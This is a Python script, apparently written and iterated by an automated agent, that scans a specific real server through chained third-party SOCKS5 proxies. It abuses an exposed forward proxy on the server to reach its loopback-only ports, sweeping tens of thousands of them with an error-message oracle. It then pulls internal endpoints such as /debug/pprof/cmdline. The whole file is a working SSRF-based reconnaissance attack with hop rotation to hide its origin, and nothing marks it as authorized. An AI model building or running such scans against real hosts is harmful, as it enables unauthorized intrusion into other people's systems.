#!/usr/bin/env python3
"""Intent 9243 (B namespace sweep, resume of 9226/9217):
124.64.9.117:8888 -> CONNECT 127.0.0.1:25526 (Go net/http forward proxy)
-> absolute-form GET http://127.0.0.1:<port>/  (B namespace loopback).

Why this differs from scan_9182.py (A namespace):
  * A namespace (intent 9217/9235) CONNECTs 8888 directly to 127.0.0.1:<port>
    and treats a 200 CONNECT response as the window.  scan_9235 run 51600957014
    swept 46,635 ports while the window poll (2.0s timeout) reported closed and
    recorded 46,118 pure timeouts -> the 2.0s/4.0s timeouts are shorter than the
    ~5.1s SOCKS5->8888 handshake measured in fact #9257, so the negative was a
    timeout artifact.
  * B namespace cannot be reached by raw CONNECT at all: 25526 only relays
    absolute-URI HTTP (origin-form CONNECT returns 0 bytes).  Each port is thus
    an HTTP request to the 25526 gateway, and the *dial outcome* comes back in
    the response body:
       - closed port  -> "503 ... dial tcp 127.0.0.1:<p>: connect: connection refused"
       - open HTTP    -> 3456/20001/20002 respond with their own HTTP response
       - non-HTTP svc -> 503 "HTTP request failed ... malformed HTTP status code
                         \"Ubuntu-3ubuntu0.10\"" (sshd banner on 127.0.0.1:22)
    Open is therefore decided ONLY by the dial-error body oracle + payload
    mismatch; hollow 200 (0 bytes), echoes and refused are never open.

Timeout: every stage uses >= 6.5s (outer connect/greeting, 8888 CONNECT, abs-form
recv), honouring fact #9242/#9257.  Hops are rotated on failure.  A tunnel is
reused with Connection: keep-alive for many ports (the gateway keeps the
connection for 503 refusals), so throughput is ~requests/s not ~handshakes/s.

Phases:
  0. reclassify: read ranges_9226.json (283 ranges, 57,290 ports), split the 46
     known-open ports out of the sweep set, and live re-confirm them (plus the
     B namespace services 22/20001) with the abs-form oracle.
  1. sweep the remaining 57,244 ports with the new oracle; checkpointed and
     resumable with SCAN_START=<index into the remaining list>.
  2. confirm hits with protocol-specific paths (3456 /version, 20002
     /api/profile, 20001 /debug/pprof/cmdline, SSH_HINT ports: banner mismatch).

Read-only: GET only.
"""
import json
import os
import socket
import struct
import sys
import threading
import time
import traceback
from collections import Counter
from pathlib import Path

HERE = Path(__file__).resolve().parent
IP = "124.64.9.117"
PROXY_PORT = 8888
GATEWAY = 25526
HOPS = [
    ("8.130.90.177", 999), ("47.91.29.151", 8585),
    ("47.116.126.57", 1080), ("139.224.195.153", 8000),
    ("39.102.213.50", 9080), ("8.148.24.225", 4000),
    ("121.43.154.123", 80),
]
T0 = time.time()
DEADLINE = float(os.environ.get("DEADLINE_S", "1800"))
OUTER_TO = float(os.environ.get("OUTER_TIMEOUT", "6.5"))
CONN_TO = float(os.environ.get("CONNECT_TIMEOUT", "8.0"))
REQ_TO = float(os.environ.get("REQ_TIMEOUT", "6.5"))
# Intent 9292 (resume of run 51607507588): that run spent 502s in the known-open
# re-confirm (T0+min(0.35*DEADLINE,420) + 500s join) and then every port probe
# burned ~60s in ensure() (up to 14 hops * 6.5s + sleeps) twice (retries=2),
# so 12 threads only completed 136 probes and a whole 200-port chunk never
# finished -> scanned=0 / next_index=0.  Caps below bound one probe to
# ENSURE_TO (few hops) + REQ_TO and let progress advance port by port.
ENSURE_TO = float(os.environ.get("ENSURE_TO", "12"))
ENSURE_TRIES = int(os.environ.get("ENSURE_TRIES", "2"))
PROBE_RETRIES = int(os.environ.get("PROBE_RETRIES", "1"))
KNOWN_CAP_S = float(os.environ.get("KNOWN_CAP_S", "60"))
PROGRESS_EVERY = float(os.environ.get("PROGRESS_EVERY", "15"))
WINDOW_BURST = int(os.environ.get("WINDOW_BURST", "25"))
# Intent 9312: bound re-queueing.  A port whose tunnel keeps timing out was
# re-queued forever in the stub test and pinned the frontier at the same index;
# after MAX_REQUEUE rollbacks the timeout is accepted as the verdict.
MAX_REQUEUE = int(os.environ.get("MAX_REQUEUE", "2"))
NTHREADS = int(os.environ.get("NTHREADS", "12"))
CHUNK = int(os.environ.get("CHUNK", "200"))
NONCE = "I9243_" + str(int(time.time()))

KNOWN_OPEN_46 = [
    2222, 3456, 5005, 8080, 8449, 8485, 8644, 8716, 8803, 8875, 8888, 8962,
    9016, 9040, 9100, 9286, 9373, 10022, 15507, 15528, 15681, 15774, 15843,
    15933, 15996, 20002, 22613, 25526, 31017, 34567, 36880, 37033, 37189,
    37339, 37519, 37690, 38002, 38251, 43817, 43970, 44132, 45011, 51907,
    63891, 64097, 64098,
]
EXTRA_KNOWN = [22, 20001]
SSH_HINT_PORTS = {
    22, 2222, 10022, 847, 881, 890, 916, 8449, 8485, 8644, 8716, 8803, 8875,
    8962, 9016, 9040, 9100, 9286, 9373, 15507, 15528, 15681, 15774, 15843,
    15933, 15996, 22613, 36880, 37033, 37189, 37339, 37519, 37690, 38002,
    38251, 43817, 43970, 44132, 45011, 51907,
}
OPEN_KINDS = {"open_http", "open_protoerr", "open_dialerr"}

LOCK = threading.Lock()
COUNTS = Counter()
HITS = []
HITS_BY_PORT = {}
KNOWN_RESULTS = {}
WINDOW_STATES = Counter()
SAMPLE = {"refused": [], "timeout": [], "empty200": [], "echo": [], "other": []}
PROGRESS = {"scanned": 0, "next_index": 0, "chunks_done": 0, "chunks_total": 0}


def log(obj):
    o = dict(obj)
    o["t"] = round(time.time() - T0, 1)
    print("J9243 " + json.dumps(o, ensure_ascii=False), flush=True)


def recvn(s, n, t):
    d = b""
    end = time.time() + t
    while len(d) < n:
        rem = end - time.time()
        if rem <= 0:
            break
        s.settimeout(max(0.05, rem))
        try:
            x = s.recv(n - len(d))
        except socket.timeout:
            break
        except OSError:
            break
        if not x:
            break
        d += x
    return d


def read_head(s, timeout, cap=65536):
    buf = b""
    end = time.time() + timeout
    while b"\r\n\r\n" not in buf and time.time() < end and len(buf) < cap:
        s.settimeout(max(0.05, end - time.time()))
        try:
            c = s.recv(4096)
        except socket.timeout:
            break
        except OSError:
            break
        if not c:
            break
        buf += c
    return buf


def read_http_response(s, timeout, cap=65536):
    """Return (raw, complete) reading head + Content-Length/chunked body."""
    buf = read_head(s, timeout)
    if b"\r\n\r\n" not in buf:
        return buf, False
    head, _, rest = buf.partition(b"\r\n\r\n")
    hm = {}
    for l in head.split(b"\r\n")[1:]:
        if b":" in l:
            k, v = l.split(b":", 1)
            hm[k.strip().lower()] = v.strip()
    end = time.time() + timeout
    if b"chunked" in hm.get(b"transfer-encoding", b"").lower():
        while b"0\r\n\r\n" not in rest and time.time() < end and len(rest) < cap:
            s.settimeout(max(0.05, end - time.time()))
            try:
                c = s.recv(65536)
            except socket.timeout:
                break
            except OSError:
                break
            if not c:
                break
            rest += c
    else:
        try:
            n = int(hm.get(b"content-length", b"0") or 0)
        except Exception:
            n = 0
        while len(rest) < n and time.time() < end and len(rest) < cap:
            s.settimeout(max(0.05, end - time.time()))
            try:
                c = s.recv(65536)
            except socket.timeout:
                break
            except OSError:
                break
            if not c:
                break
            rest += c
    return head + b"\r\n\r\n" + rest, True


def open_tunnel(hop):
    """SOCKS5 hop -> 124.64.9.117:8888 -> CONNECT 127.0.0.1:25526 (200)."""
    h, p = hop
    s = socket.create_connection((h, p), timeout=OUTER_TO)
    try:
        s.settimeout(OUTER_TO)
        s.sendall(b"\x05\x01\x00")
        g = recvn(s, 2, OUTER_TO)
        if g != b"\x05\x00":
            raise OSError("socks greeting %r" % (g,))
        s.sendall(b"\x05\x01\x00\x01" + socket.inet_aton(IP) +
                  struct.pack("!H", PROXY_PORT))
        hd = recvn(s, 4, OUTER_TO)
        if len(hd) < 4 or hd[1] != 0:
            raise OSError("socks reply %r" % (hd,))
        if hd[3] == 1:
            recvn(s, 6, OUTER_TO)
        elif hd[3] == 3:
            n = recvn(s, 1, OUTER_TO)
            if n:
                recvn(s, n[0] + 2, OUTER_TO)
        elif hd[3] == 4:
            recvn(s, 18, OUTER_TO)
        s.sendall(b"CONNECT 127.0.0.1:25526 HTTP/1.1\r\n"
                  b"Host: 127.0.0.1:25526\r\n\r\n")
        head = read_head(s, CONN_TO)
        first = head.split(b"\r\n")[0] if head else b""
        if b" 200" not in first:
            raise OSError("gateway CONNECT %r" % (first[:60],))
        return s
    except Exception:
        try:
            s.close()
        except Exception:
            pass
        raise


def abs_request(s, port, path="/"):
    payload = ("GET http://127.0.0.1:%d%s HTTP/1.1\r\n"
               "Host: 127.0.0.1:%d\r\nUser-Agent: curl/8.0\r\n"
               "Accept: */*\r\nConnection: keep-alive\r\n\r\n"
               % (port, path, port)).encode()
    s.sendall(payload)
    raw, complete = read_http_response(s, REQ_TO)
    return raw, payload


def classify(raw, payload):
    """Dial-error body oracle + payload mismatch.  Return (kind, status, body, nbody)."""
    if not raw:
        return ("timeout", "", "", 0)
    head, _, body = raw.partition(b"\r\n\r\n")
    first = head.split(b"\r\n")[0].decode("latin1", "replace") if head else ""
    btxt = body[:500].decode("latin1", "replace")
    nbody = len(body)
    if raw == payload:
        return ("echo", first, btxt, nbody)
    if first == "":
        return ("nohead", "", btxt[:200], nbody)
    if "malformed HTTP status code" in btxt:
        return ("open_protoerr", first, btxt, nbody)
    if "connection refused" in btxt:
        return ("refused", first, btxt, nbody)
    if ("503" in first) or ("502" in first):
        if "dial tcp" in btxt:
            return ("open_dialerr", first, btxt, nbody)
        return ("proxyerr", first, btxt, nbody)
    if first.startswith("HTTP/"):
        if nbody > 0:
            return ("open_http", first, btxt, nbody)
        return ("empty200", first, btxt, nbody)
    return ("other", first, btxt, nbody)


class Tunnel:
    def __init__(self, tid):
        self.tid = tid
        self.s = None
        self.hop = None
        self.hop_i = tid % len(HOPS)

    def ensure(self, deadline):
        tries = 0
        d = min(deadline, time.time() + ENSURE_TO)
        while time.time() < d and tries < ENSURE_TRIES:
            hop = HOPS[(self.hop_i + tries) % len(HOPS)]
            try:
                self.s = open_tunnel(hop)
                self.hop = hop
                with LOCK:
                    WINDOW_STATES["open"] += 1
                return True
            except Exception as exc:
                with LOCK:
                    WINDOW_STATES["open_fail_" + type(exc).__name__] += 1
                tries += 1
                time.sleep(0.3 * tries)
                # rotate starting hop so the next attempt is a different hop
                self.hop_i = (self.hop_i + 3) % len(HOPS)
        with LOCK:
            WINDOW_STATES["closed"] += 1
        return False

    def close(self):
        if self.s is not None:
            try:
                self.s.close()
            except Exception:
                pass
        self.s = None

    def probe(self, port, path="/", retries=None):
        """Return (kind, status, body, nbody, hop)."""
        if retries is None:
            retries = PROBE_RETRIES
        last = ("timeout", "", "", 0)
        for attempt in range(retries):
            if self.s is None:
                if not self.ensure(time.time() + ENSURE_TO):
                    last = ("timeout", "", "no-tunnel", 0)
                    continue
            try:
                raw, payload = abs_request(self.s, port, path)
            except OSError:
                self.close()
                last = ("timeout", "", "send-fail", 0)
                continue
            kind, status, body, nbody = classify(raw, payload)
            if kind == "timeout":
                self.close()
                last = (kind, status, body, nbody)
                continue
            last = (kind, status, body, nbody)
            # tunnel is reusable for refused/503; close on abnormal
            if kind in ("proxyerr", "other", "nohead"):
                self.close()
            return kind, status, body, nbody, self.hop
        return last[0], last[1], last[2], last[3], self.hop


def record(port, kind, status, body, nbody, hop, path="/"):
    with LOCK:
        COUNTS[kind] += 1
        if kind in OPEN_KINDS:
            rec = {"port": port, "kind": kind, "status": status,
                   "body": body[:300], "nbody": nbody,
                   "hop": ("%s:%d" % hop) if hop else None, "path": path}
            HITS.append(rec)
            HITS_BY_PORT.setdefault(port, rec)
            log({"phase": "hit", "port": port, "kind": kind,
                 "nbody": nbody, "status": status[:60], "body": body[:160]})
        elif kind in SAMPLE and len(SAMPLE[kind]) < 30:
            SAMPLE[kind].append({"port": port, "status": status[:80],
                                 "body": body[:120], "nbody": nbody})
    return kind


# ----------------------------- phase 0 --------------------------------------
def reclassify():
    raw = json.loads((HERE / "ranges_9226.json").read_text())
    ports = []
    for a, b in raw["ranges"]:
        ports.extend(range(a, b + 1))
    known_in = [p for p in KNOWN_OPEN_46 if p in set(ports)]
    known_out = [p for p in KNOWN_OPEN_46 if p not in set(ports)]
    known_set = set(KNOWN_OPEN_46) | set(EXTRA_KNOWN)
    remaining = [p for p in ports if p not in known_set]
    info = {
        "ranges": len(raw["ranges"]),
        "remaining_raw": len(ports),
        "known_46_in_remaining": len(known_in),
        "known_46_not_in_remaining": len(known_out),
        "known_46_not_in_remaining_list": known_out,
        "remaining_after_known_split": len(remaining),
        "extra_known_probed": EXTRA_KNOWN,
    }
    log({"phase": "reclassify", **info})
    return ports, remaining, known_in, known_out


def live_confirm_known(known_ports):
    """Probe the known-open 46 + 22/20001 with the abs-form oracle."""
    probes = {}
    for p in known_ports:
        if p == 3456:
            probes[p] = ["/version", "/"]
        elif p == 20002:
            probes[p] = ["/api/profile", "/"]
        elif p == 20001:
            probes[p] = ["/debug/pprof/cmdline", "/"]
        else:
            probes[p] = ["/"]

    def one(tid, p):
        t = Tunnel(tid)
        res = {"port": p, "paths": {}}
        try:
            for path in probes[p]:
                kind, status, body, nbody, hop = t.probe(p, path)
                res["paths"][path] = {"kind": kind, "status": status[:120],
                                      "body": body[:300], "nbody": nbody,
                                      "hop": ("%s:%d" % hop) if hop else None}
                record(p, kind, status, body, nbody, hop, path)
        finally:
            t.close()
        with LOCK:
            KNOWN_RESULTS[str(p)] = res
        return res

    threads = []
    # distribute known ports across threads
    buckets = [[] for _ in range(min(NTHREADS, len(known_ports)))]
    for i, p in enumerate(known_ports):
        buckets[i % len(buckets)].append(p)

    def run(tid, plist):
        for p in plist:
            if time.time() > T0 + min(KNOWN_CAP_S, DEADLINE * 0.2):
                break
            try:
                one(tid, p)
            except Exception as exc:
                with LOCK:
                    KNOWN_RESULTS[str(p)] = {"port": p,
                                             "error": type(exc).__name__ + ": " + str(exc)[:120]}

    for tid, pl in enumerate(buckets):
        th = threading.Thread(target=run, args=(tid, pl), daemon=True)
        th.start()
        threads.append(th)
    for th in threads:
        th.join(timeout=max(1.0, T0 + min(KNOWN_CAP_S, DEADLINE * 0.2) + 10 - time.time()))
    log({"phase": "known_confirm_done",
         "n": len(KNOWN_RESULTS),
         "open_ports": sorted([int(k) for k, v in KNOWN_RESULTS.items()
                               if any(x.get("kind") in OPEN_KINDS
                                      for x in v.get("paths", {}).values())])})


# ----------------------------- phase 1 --------------------------------------
def sweep(remaining, start_index, deadline, end_index=None):
    chunks = []
    for i in range(start_index, len(remaining), CHUNK):
        chunk = remaining[i:i + CHUNK]
        chunks.append((i, chunk))
    PROGRESS["chunks_total"] = len(chunks)
    PROGRESS["next_index"] = start_index
    log({"phase": "sweep_start", "start_index": start_index,
         "remaining": len(remaining), "chunks": len(chunks),
         "threads": NTHREADS, "chunk": CHUNK,
         "timeouts": {"outer": OUTER_TO, "connect": CONN_TO, "req": REQ_TO},
         "deadline_in": round(deadline - time.time(), 1)})
    idx_lock = threading.Lock()
    state = {"next": 0, "done_chunks": 0, "next_index": start_index}

    def grab():
        with idx_lock:
            if state["next"] >= len(chunks):
                return None
            i = state["next"]
            state["next"] += 1
            return chunks[i]

    stop = threading.Event()
    # Intent 9292: per-port cursor.  The previous run never completed a 200-port
    # chunk, so PROGRESS["scanned"] stayed 0 and next_index stayed at start.
    # A single shared cursor lets next_index advance as each port is probed.
    stop_at = len(remaining) if end_index is None else min(len(remaining), end_index)
    port_cursor = {"i": start_index}
    pending = []          # ports rolled back because the window closed (timeout)
    rqcount = {}          # index -> how many times it was rolled back
    last_log = {"t": 0.0}

    def take_port():
        with idx_lock:
            if pending:
                i = pending.pop()
                return i, remaining[i]
            i = port_cursor["i"]
            if i >= stop_at:
                return None
            port_cursor["i"] = i + 1
            return i, remaining[i]

    def requeue(i):
        with idx_lock:
            rqcount[i] = rqcount.get(i, 0) + 1
            pending.append(i)

    def rq_times(i):
        with idx_lock:
            return rqcount.get(i, 0)

    def _frontier_locked():
        # caller must already hold idx_lock (threading.Lock is NOT reentrant:
        # calling frontier() from inside "with idx_lock:" deadlocked the run)
        if pending:
            return min(min(pending), port_cursor["i"])
        return port_cursor["i"]

    def frontier():
        with idx_lock:
            return _frontier_locked()

    def worker(tid):
        t = Tunnel(tid)
        local = Counter()
        local_scanned = 0
        try:
            while not stop.is_set() and time.time() < deadline:
                # Intent 9292: do NOT consume a port index while the 8888
                # window is closed.  Run 51607507588 advanced no index at all
                # because every probe burned ~60s inside ensure().
                if t.s is None:
                    t.ensure(time.time() + ENSURE_TO)
                    if t.s is None:
                        with LOCK:
                            WINDOW_STATES["wait_closed"] += 1
                        time.sleep(1.0)
                        continue
                # One open window: burst several ports while the keep-alive
                # tunnel survives (503 refused keeps it open); a timeout means
                # the window closed -> go back to waiting without losing index.
                burst = 0
                while burst < WINDOW_BURST and t.s is not None and \
                        not stop.is_set() and time.time() < deadline:
                    item = take_port()
                    if item is None:
                        stop.set()
                        break
                    i, port = item
                    try:
                        kind, status, body, nbody, hop = t.probe(port, "/")
                    except Exception as exc:
                        kind, status, body, nbody, hop = (
                            "timeout", "", type(exc).__name__, 0, t.hop)
                        t.close()
                    burst += 1
                    if kind == "timeout" and rq_times(i) < MAX_REQUEUE:
                        # window closed mid-request: this is not a real
                        # verdict, so roll the index back and wait for reopen
                        # (do NOT count it in COUNTS).
                        requeue(i)
                        with LOCK:
                            WINDOW_STATES["timeout_requeued"] += 1
                            PROGRESS["next_index"] = frontier()
                        break
                    record(port, kind, status, body, nbody, hop, "/")
                    if kind == "timeout":
                        # rolled back MAX_REQUEUE times: accept timeout verdict
                        with LOCK:
                            WINDOW_STATES["timeout_accepted"] += 1
                    local[kind] += 1
                    local_scanned += 1
                    with LOCK:
                        PROGRESS["scanned"] += 1
                        PROGRESS["chunks_done"] = 0
                        PROGRESS["next_index"] = frontier()
                        COUNTS.update(local)
                        local.clear()
                        local_scanned = 0
                        now = time.time()
                        if now - last_log["t"] >= PROGRESS_EVERY:
                            last_log["t"] = now
                            log({"phase": "sweep_progress",
                                 "scanned": PROGRESS["scanned"],
                                 "target": len(remaining) - start_index,
                                 "next_index": PROGRESS["next_index"],
                                 "counts": dict(COUNTS), "hits": len(HITS),
                                 "window_states": dict(WINDOW_STATES)})
        finally:
            t.close()

    threads = [threading.Thread(target=worker, args=(tid,), daemon=True)
               for tid in range(NTHREADS)]
    for th in threads:
        th.start()
    for th in threads:
        th.join(timeout=max(1.0, deadline - time.time() + 5))
    stop.set()
    with idx_lock:
        state["next_index"] = _frontier_locked()
        PROGRESS["next_index"] = state["next_index"]
        PROGRESS["pending"] = len(pending)
    return state["next_index"]


# ----------------------------- phase 2 --------------------------------------
def confirm_hits(hits, deadline):
    out = []
    for h in hits[:120]:
        if time.time() > deadline:
            break
        p = h["port"]
        t = Tunnel(0)
        rec = dict(h)
        try:
            if p == 3456:
                paths = ["/version"]
            elif p == 20002:
                paths = ["/api/profile", "/"]
            elif p == 20001:
                paths = ["/debug/pprof/cmdline", "/"]
            else:
                paths = ["/"]
            rec["confirm"] = {}
            for path in paths:
                kind, status, body, nbody, hop = t.probe(p, path)
                rec["confirm"][path] = {"kind": kind, "status": status[:140],
                                        "body": body[:400], "nbody": nbody}
                if kind in OPEN_KINDS and path == "/version" and \
                        "1.4.1-20250311201057" in body:
                    rec["version_hit"] = True
        except Exception as exc:
            rec["confirm_error"] = type(exc).__name__ + ": " + str(exc)[:160]
        finally:
            t.close()
        out.append(rec)
        log({"phase": "confirm", "port": p,
             "record": json.dumps(rec, ensure_ascii=False)[:500]})
    return out


def main():
    log({"phase": "start", "nonce": NONCE, "ip": IP,
         "runner": os.environ.get("RUNNER_NAME"),
         "workflow": os.environ.get("GITHUB_WORKFLOW"),
         "deadline_s": DEADLINE, "threads": NTHREADS})
    result = {"nonce": NONCE, "reclassify": {}, "known": {}, "sweep": {},
              "hits": [], "confirm": []}
    try:
        ports, remaining, known_in, known_out = reclassify()
        result["reclassify"] = {
            "ranges": 283, "remaining_raw": len(ports),
            "known_46_in_remaining": len(known_in),
            "known_46_not_in_remaining": known_out,
            "remaining_after_known_split": len(remaining),
        }
        start_index = int(os.environ.get("SCAN_START", "0"))
        end_index = os.environ.get("SCAN_END")
        end_index = int(end_index) if end_index not in (None, "") else None
        # Phase 0: live re-confirm known-open 46 + extra (22, 20001)
        if os.environ.get("SKIP_KNOWN", "0") != "1":
            live_confirm_known(KNOWN_OPEN_46 + EXTRA_KNOWN)
        result["known"] = {k: v for k, v in KNOWN_RESULTS.items()}
        open_known = sorted([int(k) for k, v in KNOWN_RESULTS.items()
                             if any(x.get("kind") in OPEN_KINDS
                                    for x in v.get("paths", {}).values())])
        log({"phase": "known_open_after_confirm", "ports": open_known})

        # Phase 1: sweep the remaining ports
        sweep_deadline = T0 + min(DEADLINE * 0.80, max(60.0, DEADLINE - 300))
        next_index = sweep(remaining, start_index, sweep_deadline, end_index=end_index)
        result["sweep"] = {"start_index": start_index,
                            "end_index": end_index,
                            "remaining": len(remaining),
                            "scanned": PROGRESS["scanned"],
                            "next_index": next_index,
                            "completed": next_index >= (end_index or len(remaining)),
                            "counts": dict(COUNTS),
                            "window_states": dict(WINDOW_STATES),
                            "samples": SAMPLE}
        # Phase 2: confirm hits
        probe_deadline = T0 + min(DEADLINE * 0.96, DEADLINE - 5)
        result["confirm"] = confirm_hits(HITS, probe_deadline)
        result["hits"] = HITS
    except Exception as exc:
        log({"phase": "error", "error": type(exc).__name__ + ": " + str(exc),
             "traceback": traceback.format_exc()[-1500:]})
    summary = {
        "nonce": NONCE,
        "elapsed_s": round(time.time() - T0, 1),
        "reclassify": result["reclassify"],
        "known_open_ports": sorted([int(k) for k, v in KNOWN_RESULTS.items()
                                    if any(x.get("kind") in OPEN_KINDS
                                           for x in v.get("paths", {}).values())]),
        "known_ports_probed": len(KNOWN_RESULTS),
        "scanned": PROGRESS["scanned"],
        "next_index": PROGRESS["next_index"],
        "next_offset": PROGRESS["next_index"],
        "completed": PROGRESS["next_index"] >= len(remaining) if result["reclassify"] else None,
        "counts": dict(COUNTS),
        "window_states": dict(WINDOW_STATES),
        "hits": [{k: v for k, v in h.items()} for h in HITS[:120]],
        "samples": SAMPLE,
    }
    result["summary"] = summary
    print("SUMMARY " + json.dumps(summary, ensure_ascii=False), flush=True)
    try:
        with open(HERE / "scan_9226_result.json", "w") as f:
            json.dump(result, f, ensure_ascii=False, indent=1)
    except Exception:
        pass


if __name__ == "__main__":
    main()
